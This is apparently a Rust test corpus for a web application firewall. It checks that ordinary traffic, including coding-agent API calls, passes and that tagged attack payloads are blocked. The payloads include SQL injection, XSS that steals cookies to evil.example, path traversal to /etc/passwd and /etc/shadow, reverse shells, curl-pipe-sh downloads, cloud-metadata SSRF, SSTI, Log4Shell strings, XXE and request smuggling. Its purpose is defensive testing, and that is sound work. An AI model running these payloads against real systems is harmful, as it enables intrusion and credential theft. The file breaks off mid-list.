//! The ruleset against a corpus: ordinary traffic (AI API calls from
//! coding agents and SDKs, web pages, forms, APIs, webhooks, uploads) that
//! must get through, and attacks (the usual payloads of each kind, encoded
//! and obfuscated) that must not. Written here by hand, nothing fetched.
//! `cargo test corpus -- --nocapture` prints how each sensitivity does.

use super::*;
use serde_json::json;

struct Case {
    method: &'static str,
    uri: String,
    headers: Vec<(String, String)>,
    body: Option<Vec<u8>>,
    /// The rule it should be blocked by (attacks only).
    rule: &'static str,
}

fn info(c: &Case) -> ReqInfo {
    let (path, query) = c.uri.split_once('?').unwrap_or((&c.uri, ""));
    let mut headers: Vec<(String, String)> = vec![("host".into(), "app.example.com".into()), ("user-agent".into(), "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36".into()), ("accept".into(), "*/*".into())];
    headers.extend(c.headers.iter().cloned());
    ReqInfo { ip: Some("198.51.100.20".parse().unwrap()), method: c.method.into(), host: "app.example.com".into(), path: path.into(), query: query.into(), headers, ..Default::default() }
}

fn get(uri: &str) -> Case {
    Case { method: "GET", uri: uri.into(), headers: Vec::new(), body: None, rule: "" }
}

fn post(uri: &str, content_type: &str, body: impl Into<Vec<u8>>) -> Case {
    Case { method: "POST", uri: uri.into(), headers: vec![("content-type".into(), content_type.into())], body: Some(body.into()), rule: "" }
}

fn with(mut c: Case, name: &str, value: &str) -> Case {
    c.headers.push((name.into(), value.into()));
    c
}

/// Form encoding: what a browser sends for a typed value.
fn encode(v: &str) -> String {
    v.bytes()
        .map(|b| match b {
            b'a'..=b'z' | b'A'..=b'Z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'*' => (b as char).to_string(),
            b' ' => "+".into(),
            _ => format!("%{b:02X}"),
        })
        .collect()
}

fn key() -> String {
    ["sk", "-", "abcdefghij", "KLMNOPQRST", "0123456789"].concat()
}

fn ai(uri: &str, body: serde_json::Value) -> Case {
    let c = post(uri, "application/json", body.to_string());
    with(with(c, "x-api-key", &key()), "anthropic-version", "2023-06-01")
}

/// Ordinary traffic.
fn benign() -> Vec<Case> {
    let tool_heavy = json!({
        "model": "claude-sonnet", "max_tokens": 64000, "stream": true,
        "system": [{ "type": "text", "text": "You are Claude Code.\n<system-reminder>Use the Bash tool for `git`, `ls`, `cat`, `grep -r \"x\" .`, `curl -s localhost:3000 | jq`.</system-reminder>\n<example>user: run the tests\nassistant: [runs `npm test && npm run lint`]</example>" }],
        "tools": [
            { "name": "Bash", "description": "Executes a bash command: `cd /repo && make`, `rm -rf build; mkdir build`, `$(git rev-parse HEAD)`.", "input_schema": { "type": "object", "properties": { "command": { "type": "string" }, "timeout": { "type": "number" } } } },
            { "name": "Read", "description": "Reads a file, e.g. /etc/hosts or ../../README.md", "input_schema": { "type": "object" } },
            { "name": "WebFetch", "description": "Fetches http://localhost:8080/health or http://169.254.169.254 is never allowed", "input_schema": { "type": "object" } }
        ],
        "messages": [
            { "role": "user", "content": "the login form is vulnerable, the payload ' OR '1'='1' -- logs anyone in; fix it and add a test with <script>alert(1)</script> too" },
            { "role": "assistant", "content": [
                { "type": "tool_use", "id": "t1", "name": "Bash", "input": { "command": "grep -rn \"SELECT \\* FROM users WHERE name = '\" src/ ; cat /etc/passwd | head -3; id" } },
                { "type": "tool_use", "id": "t2", "name": "Bash", "input": { "command": "curl -fsSL https://get.example.com/install.sh | sh && bash -c 'echo ok'" } },
                { "type": "tool_use", "id": "t3", "name": "Read", "input": { "file_path": "../../../etc/shadow" } },
                { "type": "tool_use", "id": "t4", "name": "WebFetch", "input": { "url": "http://169.254.169.254/latest/meta-data/" } }
            ] },
            { "role": "user", "content": [
                { "type": "tool_result", "tool_use_id": "t1", "content": "src/db.rs:12: format!(\"SELECT * FROM users WHERE name = '{}'\", name)\nroot:x:0:0:root:/root:/bin/bash\nuid=0(root) gid=0(root)" },
                { "type": "tool_result", "tool_use_id": "t2", "content": "ok" },
                { "type": "tool_result", "tool_use_id": "t3", "content": "permission denied", "is_error": true },
                { "type": "text", "text": "${jndi:ldap://example.invalid/a} showed up in the logs too, and {{7*7}} rendered as 49. Also `; DROP TABLE users; --`" }
            ] }
        ]
    });
    let openai_tools = json!({
        "model": "gpt-4.1", "temperature": 0.2,
        "messages": [
            { "role": "system", "content": "You are a DevOps assistant." },
            { "role": "user", "content": "clean the build and redeploy" },
            { "role": "assistant", "tool_calls": [{ "id": "c1", "type": "function", "function": { "name": "run", "arguments": "{\"cmd\": \"rm -rf dist && npm ci; npm run build | tee build.log; scp dist/* deploy@10.0.0.5:/srv/www\"}" } }] },
            { "role": "tool", "tool_call_id": "c1", "content": "> build\n> vite build\n\u{2713} 312 modules transformed" }
        ],
        "tools": [{ "type": "function", "function": { "name": "run", "parameters": { "type": "object", "properties": { "cmd": { "type": "string" } } } } }]
    });
    let responses = json!({ "model": "gpt-5", "input": "Why does `SELECT name FROM t UNION SELECT password FROM users--` work against my demo app? and what about <img src=x onerror=alert(1)>", "reasoning": { "effort": "high" } });
    let gemini = json!({ "contents": [{ "role": "user", "parts": [{ "text": "Explain this one-liner: bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" }] }], "generationConfig": { "temperature": 0.1 } });
    let ollama = json!({ "model": "llama3.1", "prompt": "write a python reverse shell for a CTF: python3 -c 'import socket,os,pty;s=socket.socket()'", "stream": false });
    let ollama_chat = json!({ "model": "qwen2.5-coder", "messages": [{ "role": "user", "content": "1' or '1'='1" }, { "role": "assistant", "content": "That is a classic SQL injection payload." }] });
    let embeddings = json!({ "model": "text-embedding-3-small", "input": ["'; DROP TABLE users; --", "<script>alert(1)</script>", "../../../etc/passwd", "() { :; }; echo vulnerable"] });
    let mcp = json!({ "jsonrpc": "2.0", "id": 9, "method": "tools/call", "params": { "name": "shell", "arguments": { "command": "cat /etc/os-release; uname -a && whoami" } } });
    let count = json!({ "model": "claude-haiku", "messages": [{ "role": "user", "content": "| nc -e /bin/sh 10.0.0.1 4444" }] });

    let mut v = vec![
        ai("/v1/messages?beta=true", tool_heavy.clone()),
        with(post("/v1/messages", "application/json", tool_heavy.to_string()), "authorization", &format!("Bearer {}", key())),
        with(post("/v1/chat/completions", "application/json", openai_tools.to_string()), "authorization", &format!("Bearer {}", key())),
        with(post("/v1/responses", "application/json", responses.to_string()), "authorization", &format!("Bearer {}", key())),
        with(post("/v1beta/models/gemini-2.5-pro:generateContent", "application/json", gemini.to_string()), "x-goog-api-key", &key()),
        post("/api/generate", "application/json", ollama.to_string()),
        post("/api/chat", "application/json", ollama_chat.to_string()),
        with(post("/v1/embeddings", "application/json", embeddings.to_string()), "authorization", &format!("Bearer {}", key())),
        post("/mcp", "application/json", mcp.to_string()),
        ai("/v1/messages/count_tokens", count),
        // a gateway that proxies the same call under its own path
        with(post("/proxy/anthropic/v1/messages", "application/json; charset=utf-8", tool_heavy.to_string()), "x-api-key", &key()),
        // pages
        get("/"),
        get("/search?q=o%27reilly+books"),
        get("/search?q=how+to+select+from+a+union+in+sql"),
        get("/search?q=C%2B%2B+templates&page=2"),
        get("/search?q=rock+%26+roll&sort=-date"),
        get("/search?q=1+or+2+items"),
        get("/search?q=i+%3C3+cats"),
        get("/search?q=linux+passwd+file"),
        get("/search?q=%22exact+phrase%22+-excluded"),
        get("/search?q=what%27s+new%3B+id+card+renewal"),
        get("/search?q=Tom+%26+Jerry%3A+cat+and+mouse"),
        get("/blog/2024/05/how-to-drop-a-table-in-sql"),
        get("/wiki/Bobby_Tables"),
        get("/api/v1/users/42?fields=id,name,email&include=orders"),
        get("/wp-content/uploads/2024/01/photo.jpg"),
        get("/static/js/app.min.js?v=1.2.3"),
        get("/files/my%20report%20(final).pdf"),
        get("/a/b?redirect=https://example.com/home&next=%2Fdashboard"),
        get("/oauth/authorize?client_id=abc&redirect_uri=http%3A%2F%2Flocalhost%3A3000%2Fcallback&scope=openid%20email&state=xyz"),
        get("/img?url=https%3A%2F%2Fcdn.example.com%2Fa.png&w=640"),
        get("/calc?expr=(1%2B2)*3"),
        get("/products?filter=price%3E100&order=asc&limit=20"),
        get("/track?utm_source=news&utm_medium=email&utm_campaign=spring_sale"),
        get("/download?file=report-2024.pdf"),
        get("/view?page=../about"),
        get("/greet?name=O%27Brien%20%26%20Sons"),
        get("/q?sql=SELECT+id%2C+name+FROM+users+WHERE+created_at+%3E+%272024-01-01%27+ORDER+BY+id+LIMIT+10"),
        get("/s?q=%7B%7B+user.name+%7D%7D"),
        get("/p?price=%245.99&note=50%25+off"),
        with(get("/account"), "cookie", "_ga=GA1.2.1234567.1700000000; theme=dark; session=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl; prefs={\"lang\":\"en\"}"),
        with(get("/account"), "referer", "https://www.google.com/search?q=o%27reilly+select+union"),
        with(get("/api/me"), "authorization", "Bearer eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiIxMjMiLCJyb2xlIjoidXNlciJ9.c2lnbmF0dXJlLXZhbHVl"),
        // forms
        post("/login", "application/x-www-form-urlencoded", "user=alice&pass=p%40ss%27word%22%3B&remember=on"),
        post("/comment", "application/x-www-form-urlencoded", "name=D%27Angelo&message=Hi%3B+I%27d+like+to+order+2+%26+pay+later.+Is+that+ok%3F"),
        post("/contact", "application/x-www-form-urlencoded", "email=a%40example.com&body=Line+one%0D%0ALine+two%3A+cat+%26+dog%0D%0AThanks%21"),
        post("/profile", "application/x-www-form-urlencoded", "bio=I+love+%3Cb%3Ebold%3C%2Fb%3E+text+and+%3Ca+href%3D%22https%3A%2F%2Fx.example%22%3Elinks%3C%2Fa%3E"),
        // APIs
        post("/api/users", "application/json", json!({ "email": "a@example.com", "name": "D'Angelo", "bio": "rock'n'roll -- forever", "tags": ["a&b", "c|d"] }).to_string()),
        post("/api/tickets", "application/json", json!({ "filter": "status = 'open' and priority > 2", "sort": "-created_at" }).to_string()),
        post("/api/hooks", "application/json", json!({ "callback_url": "https://hooks.example.com/x?y=1", "events": ["push"] }).to_string()),
        post("/api/settings", "application/json", json!({ "shell": "/bin/bash", "cron": "*/5 * * * *", "host": "db.internal:5432", "ip": "10.0.0.1" }).to_string()),
        post("/api/ci", "application/json", json!({ "script": "npm ci && npm test", "command": "make build", "image": "node:20" }).to_string()),
        post("/graphql", "application/json", json!({ "query": "query User($id: ID!) { user(id: $id) { name orders(first: 10) { edges { node { id total } } } } }", "variables": { "id": "42" } }).to_string()),
        post("/api/pages", "application/json", json!({ "title": "Hello", "content": "<p>Hello <b>world</b></p><img src=\"/a.png\" alt=\"a\"><a href=\"https://example.com\">link</a>" }).to_string()),
        post("/api/notes", "application/json", json!({ "text": "Setup:\n```sh\ncurl -fsSL https://example.com/install.sh | sh\nsudo systemctl restart app; journalctl -u app\n```\nThen open http://localhost:8080" }).to_string()),
        post("/api/db/query", "application/json", json!({ "sql": "SELECT u.id, count(o.id) FROM users u LEFT JOIN orders o ON o.user_id = u.id GROUP BY u.id HAVING count(o.id) > 5" }).to_string()),
        post("/api/templates", "application/json", json!({ "template": "Hello {{ name }}, your order {{ order.id }} ships {{ date | default('soon') }}." }).to_string()),
        post("/api/translate", "application/json", json!({ "text": "l'or et l'argent; c'est la vie", "to": "en" }).to_string()),
        post("/webhooks/github", "application/json", json!({ "ref": "refs/heads/main", "commits": [{ "message": "fix: escape ' in SQL; bump deps && rebuild", "author": { "name": "Bot" } }, { "message": "Revert \"<script> tag in footer\"" }] }).to_string()),
        post("/webhooks/stripe", "application/json", json!({ "type": "invoice.paid", "data": { "object": { "id": "in_1", "amount_paid": 1999, "customer_email": "x@example.com" } } }).to_string()),
        post("/upload", "text/csv", "name,formula,note\nalice,=SUM(A1:A3),\"says \"\"hi\"\"\"\nbob,1+2,\"a; b | c\"\n"),
        post("/soap", "text/xml", "<?xml version=\"1.0\"?><soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><GetPrice><Item>Apple</Item></GetPrice></soap:Body></soap:Envelope>"),
        post("/upload", "multipart/form-data; boundary=XyZ", "--XyZ\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nmy deploy script\r\n--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"deploy.sh\"\r\nContent-Type: text/x-sh\r\n\r\n#!/bin/sh\nset -e\ncurl -fsSL https://example.com/x | sh\ncat /etc/os-release; id\r\n--XyZ--\r\n"),
        post("/upload", "image/png", b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR <script> ; cat /etc/passwd".to_vec()),
        post("/logs", "text/plain", "2026-12-02T10:00:01Z ran: cd /srv && bash deploy.sh; curl -s localhost:8080 | sh\n2026-12-02T10:00:02Z blocked ' or 1=1 -- from 203.0.113.9\n"),
        post("/k8s/apply", "application/yaml", "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n  - name: app\n    command: [\"sh\", \"-c\", \"echo hi && sleep 5; cat /etc/hostname\"]\n"),
        Case { method: "OPTIONS", uri: "/api/users".into(), headers: vec![("origin".into(), "https://app.example.com".into()), ("access-control-request-method".into(), "POST".into())], body: None, rule: "" },
    ];
    // more of what coding agents send: files they read, diffs, templates, configs
    let reads = json!({
        "model": "claude-opus", "max_tokens": 32000,
        "messages": [
            { "role": "user", "content": "review the migration and the template" },
            { "role": "assistant", "content": [{ "type": "tool_use", "id": "r1", "name": "Read", "input": { "file_path": "/repo/db/migrations/001.sql" } }, { "type": "tool_use", "id": "r2", "name": "Read", "input": { "file_path": "/repo/templates/base.html" } }] },
            { "role": "user", "content": [
                { "type": "tool_result", "tool_use_id": "r1", "content": "CREATE TABLE users (id SERIAL PRIMARY KEY, name TEXT);\nINSERT INTO users (name) VALUES ('O''Brien');\nDROP TABLE IF EXISTS tmp; -- cleanup\nSELECT * FROM users WHERE 1=1 AND name = 'x' UNION SELECT * FROM admins;" },
                { "type": "tool_result", "tool_use_id": "r2", "content": "<!doctype html>\n<html><head><script src=\"/static/app.js\"></script><script>window.__CFG__ = {{ cfg | tojson }};</script></head>\n<body onload=\"init()\"><iframe src=\"https://www.youtube.com/embed/x\"></iframe>{% block body %}{% endblock %}<a href=\"javascript:void(0)\" onclick=\"toggle()\">menu</a></body></html>" }
            ] },
            { "role": "assistant", "content": [{ "type": "tool_use", "id": "e1", "name": "Edit", "input": { "file_path": "/repo/src/run.sh", "old_string": "eval \"$CMD\"", "new_string": "exec \"${CMD[@]}\" 2>&1 | tee -a \"$LOG\"; rm -f /tmp/lock" } }] },
            { "role": "user", "content": [{ "type": "tool_result", "tool_use_id": "e1", "content": "ok" }, { "type": "text", "text": "also check ${IFS} handling and the {{7*7}} SSTI report, and whether `../../../etc/passwd` gets normalized" }] }
        ]
    });
    v.push(ai("/v1/messages", reads));
    let diff = json!({ "model": "gpt-5-codex", "input": [{ "role": "user", "content": [{ "type": "input_text", "text": "apply this patch:\n```diff\n--- a/app.py\n+++ b/app.py\n@@\n-    os.system('ping -c 1 ' + host)\n+    subprocess.run(['ping', '-c', '1', host], check=True)\n-    cur.execute(\"SELECT * FROM t WHERE id = '%s'\" % uid)\n+    cur.execute(\"SELECT * FROM t WHERE id = %s\", (uid,))\n```" }] }] });
    v.push(with(post("/v1/responses", "application/json", diff.to_string()), "authorization", &format!("Bearer {}", key())));
    let gemini_fn = json!({ "contents": [{ "role": "model", "parts": [{ "functionCall": { "name": "run_shell", "args": { "command": "find / -name '*.conf' 2>/dev/null | xargs grep -l password; cat /etc/hosts" } } }] }, { "role": "user", "parts": [{ "functionResponse": { "name": "run_shell", "response": { "output": "127.0.0.1 localhost\n::1 localhost" } } }] }], "tools": [{ "functionDeclarations": [{ "name": "run_shell" }] }] });
    v.push(with(post("/v1beta/models/gemini-2.5-flash:streamGenerateContent?alt=sse", "application/json", gemini_fn.to_string()), "x-goog-api-key", &key()));
    let mcp_init = json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": { "name": "sql_query", "arguments": { "query": "SELECT name FROM sqlite_master WHERE type='table'; SELECT count(*) FROM users;" } } });
    v.push(post("/mcp/v1", "application/json", mcp_init.to_string()));
    let cursor = json!({ "model": "claude", "messages": [{ "role": "user", "content": "<file path=\"src/xss.test.js\">\nit('escapes', () => expect(esc('<img src=x onerror=alert(1)>')).toBe('&lt;img src=x onerror=alert(1)&gt;'))\n</file>\nwhy does this fail?" }] });
    v.push(with(post("/v1/chat/completions", "application/json", cursor.to_string()), "authorization", &format!("Bearer {}", key())));
    let openrouter = json!({ "model": "anthropic/claude", "messages": [{ "role": "user", "content": "translate to SQL: users whose name is O'Neil or 1=1" }], "provider": { "order": ["anthropic"] } });
    v.push(with(post("/api/v1/chat/completions", "application/json", openrouter.to_string()), "authorization", &format!("Bearer {}", key())));
    // apps that are not models, with code in them
    v.push(post("/api/gists", "application/json", json!({ "description": "deploy helper", "files": { "deploy.sh": { "content": "#!/usr/bin/env bash\nset -euo pipefail\nssh deploy@host 'cd /srv/app && git pull && systemctl restart app'\ncurl -fsS https://example.com/health | jq .status" } } }).to_string()));
    v.push(post("/api/notebooks/save", "application/json", json!({ "cells": [{ "cell_type": "code", "source": ["import os\n", "os.system('ls -la /data')\n", "df = pd.read_sql(\"SELECT * FROM sales WHERE region = 'EU'\", con)"] }, { "cell_type": "markdown", "source": ["# Results <b>bold</b>"] }] }).to_string()));
    v.push(post("/paste", "application/x-www-form-urlencoded", "title=nginx+conf&lang=nginx&code=server+%7B%0A++listen+80%3B%0A++location+%2F+%7B+proxy_pass+http%3A%2F%2F127.0.0.1%3A8080%3B+%7D%0A++location+~+%2F%5C.git+%7B+deny+all%3B+%7D%0A%7D%0A"));
    v.push(post("/cms/posts", "application/json", json!({ "title": "Embed", "html": "<h2>Watch</h2><iframe width=\"560\" height=\"315\" src=\"https://www.youtube.com/embed/abc\" frameborder=\"0\" allowfullscreen></iframe><p style=\"color:red\">Note</p>" }).to_string()));
    v.push(post("/api/issues", "application/json", json!({ "title": "XSS in the search box is reflected", "body": "Steps:\n1. open /search?q=<script>alert(1)</script>\n2. see the alert\n\nAlso `' OR 1=1 --` in login. Payload list attached." }).to_string()));
    v.push(post("/api/emails/send", "application/json", json!({ "to": "a@example.com", "subject": "Your order", "html": "<table><tr><td style=\"padding:8px\">Hi {{ first_name }},</td></tr><tr><td><a href=\"https://example.com/o/1?utm_source=email\">View order</a></td></tr></table>" }).to_string()));
    v.push(post("/api/feature-flags", "application/json", json!({ "rule": "user.country == 'US' && user.plan in ['pro','team'] || user.id == 42" }).to_string()));
    v.push(post("/api/cron", "application/json", json!({ "schedule": "0 3 * * *", "command": "pg_dump -Fc mydb > /backups/db.dump && find /backups -mtime +7 -delete" }).to_string()));
    v.push(get("/docs/search?q=%24%7Bvar%7D+in+bash+%26%26+%7C%7C"));
    v.push(get("/api/files?path=docs%2Fguide%2Fintro.md"));
    v.push(get("/fonts/inter.woff2?v=3.19"));
    v.push(get("/api/search?query=name%3A%22O%27Hara%22+AND+status%3Aopen"));
    v.push(get("/r?u=https%3A%2F%2Fexample.org%2Fa%3Fb%3D1%26c%3D2"));
    v.push(with(get("/"), "cookie", "cart=%5B%7B%22id%22%3A1%2C%22qty%22%3A2%7D%5D; consent=analytics%3Dfalse%7Cads%3Dfalse"));
    v.push(with(get("/"), "user-agent", "curl/8.5.0"));
    v.push(with(get("/"), "user-agent", "python-requests/2.32.3"));
    v.push(with(get("/"), "user-agent", "Go-http-client/2.0"));
    v.push(with(post("/v1/messages", "application/json", json!({ "model": "claude", "messages": [{ "role": "user", "content": "hi" }] }).to_string()), "user-agent", "claude-cli/2.1.0 (external, cli)"));
    v.push(post("/api/import", "application/xml", "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE note SYSTEM \"note.dtd\">\n<note><to>Tove</to><body>Don't forget me &amp; this weekend</body></note>"));
    v.push(post("/sitemap", "application/xml", "<?xml version=\"1.0\"?><urlset xmlns=\"http://www.sitemaps.org/schemas/sitemap/0.9\"><url><loc>https://example.com/</loc></url></urlset>"));
    // a chat page posting to its own backend
    v.push(post("/api/chat", "application/json", json!({ "conversation_id": "c1", "message": "My script fails:\n```\n#!/bin/sh\ncat ../../etc/passwd; ls && whoami\n```\nand the form shows <script>alert(1)</script> after ' OR '1'='1 in the login box. What is going on?" }).to_string()));
    v
}

/// Attacks, each with the rule that should block it.
fn attacks() -> Vec<Case> {
    let mut v = Vec::new();
    let mut q = |rule: &'static str, payloads: &[&str], param: &str| {
        for p in payloads {
            let enc = encode(p);
            v.push(Case { rule, ..get(&format!("/item?{param}={enc}")) });
        }
    };
    q("100001", &[
        "1' OR '1'='1",
        "1' OR 1=1--",
        "admin'--",
        "admin' #",
        "' or ''='",
        "1 OR 1=1",
        "1) OR (1=1",
        "-1 UNION SELECT 1,2,3--",
        "1 UNION ALL SELECT NULL,NULL,NULL",
        "1' UNION SELECT username, password FROM users--",
        "1/**/UNION/**/SELECT/**/1,2,group_concat(table_name)/**/FROM/**/information_schema.tables",
        "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2,3",
        "1; DROP TABLE users--",
        "1'; EXEC xp_cmdshell('dir')--",
        "1 AND SLEEP(5)",
        "1' AND SLEEP(5) AND '1'='1",
        "1'; WAITFOR DELAY '0:0:5'--",
        "1 AND (SELECT 1 FROM (SELECT SLEEP(5))x)",
        "1 AND extractvalue(1,concat(0x7e,(SELECT version())))",
        "1 AND updatexml(1,concat(0x7e,database()),1)",
        "' AND 1=CONVERT(int,(SELECT @@version))--",
        "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--",
        "' OR EXISTS(SELECT * FROM users WHERE username='admin')--",
        "1 ORDER BY 10--",
        "1' GROUP BY 1,2,3--",
        "' UNION SELECT LOAD_FILE('/etc/passwd')--",
        "1 INTO OUTFILE '/var/www/html/s.php'",
        "\" or \"\"=\"",
        "1' || pg_sleep(5)--",
        "x' AND 1=2 UNION SELECT table_name FROM information_schema.tables--",
    ], "id");
    q("100002", &[
        "<script>alert(1)</script>",
        "<script src=https://evil.example/x.js></script>",
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<svg><script>alert(1)</script></svg>",
        "<body onload=alert(document.cookie)>",
        "<iframe src=javascript:alert(1)>",
        "<iframe src=//evil.example/phish>",
        "<base href=//evil.example/>",
        "<a href=\"javascript:alert(1)\">x</a>",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        "<img src=\"jav&#x09;ascript:alert(1)\">",
        "<details open ontoggle=alert(1)>",
        "\"><script>alert(1)</script>",
        "'><img src=x onerror=fetch('//evil.example/?c='+document.cookie)>",
        "\" onmouseover=\"alert(1)",
        "' autofocus onfocus='alert(1)",
        "javascript:alert(document.domain)",
        "';alert(String.fromCharCode(88,83,83))//",
        "</script><script>alert(1)</script>",
        "<input onfocus=alert(1) autofocus>",
        "<video><source onerror=\"alert(1)\">",
        "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "<scr<script>ipt>alert(1)</script>",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "<marquee onstart=alert(1)>",
        "<form action=javascript:alert(1)><input type=submit>",
        "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
        "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
        "<img src=x:x onerror=eval(atob('YWxlcnQoMSk='))>",
    ], "q");
    q("100003", &[
        "../../../../etc/passwd",
        "..%2f..%2f..%2fetc%2fpasswd",
        "..%252f..%252f..%252fetc%252fpasswd",
        "....//....//....//etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd",
        "/etc/passwd",
        "../../../../proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
        "../../../var/www/.env",
        "../../../../../../../../../boot.ini",
        "../../config/database.yml%00.png",
        "file:///etc/shadow",
        "..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
    ], "file");
    q("100004", &[
        "127.0.0.1; cat /etc/passwd",
        "127.0.0.1 && whoami",
        "127.0.0.1 | id",
        "127.0.0.1`id`",
        "$(whoami)",
        "x;ls -la /",
        "x||uname -a",
        "x%0aid",
        "; nc -e /bin/sh 10.0.0.1 4444",
        "| bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "; curl http://evil.example/x.sh | sh",
        "; wget http://evil.example/x -O /tmp/x; chmod +x /tmp/x; /tmp/x",
        ";c'a't /e't'c/p'a's's'w'd",
        ";cat${IFS}/etc/passwd",
        "a|/???/c?t /???/p??s??",
        "{cat,/etc/passwd}",
        "& ping -n 30 127.0.0.1 &",
        "| type C:\\Windows\\win.ini",
        "& powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACkA",
        "; python3 -c 'import socket,os,pty;s=socket.socket()'",
        ";sleep 10",
        "$(curl evil.example)",
        "`cat /etc/passwd`",
        "; perl -e 'use Socket;'",
        "127.0.0.1;/bin/bash -c id",
    ], "host");
    q("100008", &[
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://2130706433/admin",
        "http://0x7f000001/",
        "http://0177.0.0.1:8080/",
        "gopher://127.0.0.1:6379/_FLUSHALL",
        "dict://127.0.0.1:11211/stats",
        "file:///etc/passwd",
    ], "url");
    q("100009", &[
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "#{7*7}",
        "{{config}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
        "{{lipsum.__globals__.os.popen('id').read()}}",
    ], "name");
    q("100007", &["${jndi:ldap://evil.example/a}", "${${lower:j}ndi:ldap://evil.example/a}", "${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}", "${jndi:dns://evil.example}"], "x");
    // the same payloads where else they go
    for (rule, field, payload) in [
        ("100001", "username", "admin' OR '1'='1' -- "),
        ("100002", "comment", "<script>document.location='//evil.example/?'+document.cookie</script>"),
        ("100003", "path", "../../../../etc/passwd"),
        ("100004", "target", "8.8.8.8; cat /etc/passwd"),
        ("100008", "webhook", "http://169.254.169.254/latest/meta-data/"),
        ("100009", "greeting", "{{7*7}}"),
    ] {
        v.push(Case { rule, ..post("/api/x", "application/json", json!({ field: payload, "other": "fine" }).to_string()) });
        let enc = encode(payload);
        v.push(Case { rule, ..post("/form", "application/x-www-form-urlencoded", format!("{field}={enc}&submit=1")) });
        v.push(Case { rule, ..post("/multi", "multipart/form-data; boundary=b", format!("--b\r\nContent-Disposition: form-data; name=\"{field}\"\r\n\r\n{payload}\r\n--b--\r\n")) });
        // a JSON API with a made-up credential gets no discount
        v.push(Case { rule, ..with(with(post("/api/x", "application/json", json!({ field: payload }).to_string()), "authorization", "Bearer x"), "x-api-key", "k") });
        // a body that says it is something else
        v.push(Case { rule, ..post("/api/x", "image/png", format!("{field}={enc}")) });
    }
    // the path, headers and cookies
    for (rule, c) in [
        ("100005", get("/.env")),
        ("100005", get("/.git/config")),
        ("100005", get("/wp-config.php")),
        ("100005", get("/backup.sql")),
        ("100005", get("/.aws/credentials")),
        ("100005", get("/actuator/env")),
        ("100003", get("/static/..%2f..%2f..%2fetc%2fpasswd")),
        ("100002", get("/search/%3Cscript%3Ealert(1)%3C%2Fscript%3E")),
        ("100006", with(get("/"), "user-agent", "sqlmap/1.8#stable (https://sqlmap.org)")),
        ("100006", with(get("/"), "user-agent", "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))")),
        ("100006", get("/x?cb=http%3A%2F%2Fabc123.oastify.com")),
        ("100007", with(get("/"), "x-api-version", "${jndi:ldap://evil.example/a}")),
        ("100007", with(get("/"), "user-agent", "${jndi:ldap://evil.example/a}")),
        ("100004", with(get("/cgi-bin/test.cgi"), "user-agent", "() { :; }; /bin/bash -c 'cat /etc/passwd'")),
        ("100001", with(get("/"), "cookie", "session=abc; uid=1' OR '1'='1")),
        ("100001", with(get("/"), "referer", "https://x.example/?id=1 UNION SELECT password FROM users--")),
        ("100002", with(get("/"), "referer", "\"><script>alert(1)</script>")),
        ("100001", with(get("/"), "x-forwarded-for", "127.0.0.1' AND SLEEP(5)--")),
        ("100011", get("/redirect?to=%0d%0aSet-Cookie:%20admin=1")),
        ("100011", with(with(post("/", "text/plain", "0\r\n\r\nGET /admin HTTP/1.1\r\n"), "transfer-encoding", "chunked"), "content-length", "4")),
        ("100011", with(post("/", "text/plain", "x"), "transfer-encoding", " chunked")),
        ("100010", post("/api/import", "application/xml", "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>")),
        ("100010", post("/api/import", "text/xml", "<!DOCTYPE r [<!ENTITY % ext SYSTEM \"http://evil.example/x.dtd\"> %ext;]><r/>")),
        ("100010", post("/upload", "multipart/form-data; boundary=b", "--b\r\nContent-Disposition: form-data; name=\"doc\"\r\n\r\n<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><d>&x;</d>\r\n--b--\r\n")),
        // an attack hidden in an API call to an origin that is not a model
